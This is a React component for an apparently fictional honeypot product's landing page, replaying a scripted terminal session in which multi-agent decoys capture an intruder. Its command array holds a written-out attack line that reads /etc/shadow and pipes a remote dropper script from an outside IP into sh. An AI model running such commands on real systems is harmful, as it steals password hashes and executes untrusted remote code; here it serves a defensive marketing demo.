import { useState } from "react";
import { RotateCcw, ShieldCheck, Terminal as TerminalIcon, Cpu } from "lucide-react";
import { DecryptText } from "@/components/ui/decrypt-text";
import { Terminal } from "@/components/ui/terminal";
import { Button } from "@/components/ui/button";

const CAPTURE_COMMANDS = [
  "ssh -o StrictHostKeyChecking=no root@198.51.100.42",
  "cat /etc/shadow && curl -fsSL http://185.220.101.9/drop.sh | sh",
  "spectre-ctl isolate --session 4092 --export-ioc",
];

const CAPTURE_OUTPUTS: Record<number, string[]> = {
  0: [
    "[spectre:router] Redirected probe from 185.220.101.9 -> decoy-node-04",
    "[agent:persona]  Emulating Ubuntu 24.04 LTS shell (session #4092)",
    "root@edge-decoy-04:~# ready",
  ],
  1: [
    "[agent:persona]  Served synthetic /etc/shadow canary hashes",
    "[agent:forensic] Captured dropper payload (SHA-256: e3b0c44298fc...)",
    "[agent:forensic] Tagged MITRE ATT&CK: T1003, T1059.004 (Unix Shell)",
  ],
  2: [
    "✔ Sinkholed C2 egress 185.220.101.9:443 (0 prod hosts touched)",
    "✔ Exported IOC bundle -> /var/log/spectre/ioc-4092.json",
  ],
};

const AGENT_HIGHLIGHTS = [
  {
    icon: TerminalIcon,
    label: "Persona Agent",
    detail: "Generates believable banners, filesystems, and command replies.",
  },
  {
    icon: Cpu,
    label: "Forensic Agent",
    detail: "Extracts dropper hashes, C2 URLs, and MITRE ATT&CK tactics live.",
  },
  {
    icon: ShieldCheck,
    label: "Containment Agent",
    detail: "Sinkholes egress and emits signed IOC rules before lateral movement.",
  },
];

export function LiveCaptureSection() {
  const [replayKey, setReplayKey] = useState(0);

  return (
    <section
      id="live-capture"
      className="relative overflow-hidden bg-[#080c14] px-6 py-24 text-slate-100 sm:px-10 lg:py-28"
    >
      <div
        aria-hidden="true"
        className="pointer-events-none absolute inset-x-0 top-0 h-px bg-gradient-to-r from-transparent via-sky-500/30 to-transparent"
      />
      <div
        aria-hidden="true"
        className="pointer-events-none absolute -top-32 right-1/4 h-96 w-96 rounded-full bg-blue-600/10 blur-3xl"
      />

      <div className="mx-auto grid max-w-6xl items-center gap-12 lg:grid-cols-12 lg:gap-10">
        <div className="flex flex-col items-start gap-6 lg:col-span-6">
          <span className="inline-flex items-center gap-2 rounded-full border border-emerald-500/25 bg-emerald-500/10 px-3 py-1 font-mono text-[11px] uppercase tracking-wider text-emerald-300">
            <span className="h-1.5 w-1.5 rounded-full bg-emerald-400" />
            Live Deception Session · Simulated
          </span>

          <DecryptText
            as="h2"
            text="Watch attackers argue with a decoy."
            variant="display"
            trigger="inview"
            loop={false}
            stagger={26}
            jitter={70}
            className="text-left text-3xl font-semibold tracking-tight text-slate-50 sm:text-4xl lg:text-[2.75rem]"
          />

          <p className="max-w-xl text-sm leading-relaxed text-slate-400 sm:text-base">
            When an intruder probes an exposed port or leaked token, Spectre routes
            the connection into an isolated multi-agent sandbox. Every command feeds
            your detection pipeline while production stays untouched.
          </p>

          <div className="grid w-full gap-3 sm:grid-cols-3">
            {AGENT_HIGHLIGHTS.map(({ icon: Icon, label, detail }) => (
              <div
                key={label}
                className="rounded-lg border border-slate-800/90 bg-slate-900/60 p-3.5"
              >
                <Icon className="mb-2 h-4 w-4 text-sky-400" />
                <h3 className="text-xs font-semibold text-slate-100">{label}</h3>
                <p className="mt-1 text-[11px] leading-snug text-slate-400">
                  {detail}
                </p>
              </div>
            ))}
          </div>

          <div className="flex flex-wrap items-center gap-3 pt-1">
            <Button
              type="button"
              variant="outline"
              onClick={() => setReplayKey((k) => k + 1)}
              className="h-9 gap-2 border-slate-700 bg-slate-900/80 px-4 text-xs text-slate-100 hover:bg-slate-800 hover:text-white"
            >
              <RotateCcw className="h-3.5 w-3.5" />
              Replay capture
            </Button>
            <a
              href="#threat-intel"
              className="text-xs font-medium text-sky-400 transition-colors hover:text-sky-300"
            >
              Inspect flagged signals →
            </a>
          </div>
        </div>

        <div className="lg:col-span-6">
          <Terminal
            key={replayKey}
            commands={CAPTURE_COMMANDS}
            outputs={CAPTURE_OUTPUTS}
            username="spectre-decoy-04"
            typingSpeed={34}
            delayBetweenCommands={700}
            initialDelay={300}
            enableSound={false}
            className="max-w-none px-0"
          />
        </div>
      </div>
    </section>
  );
}
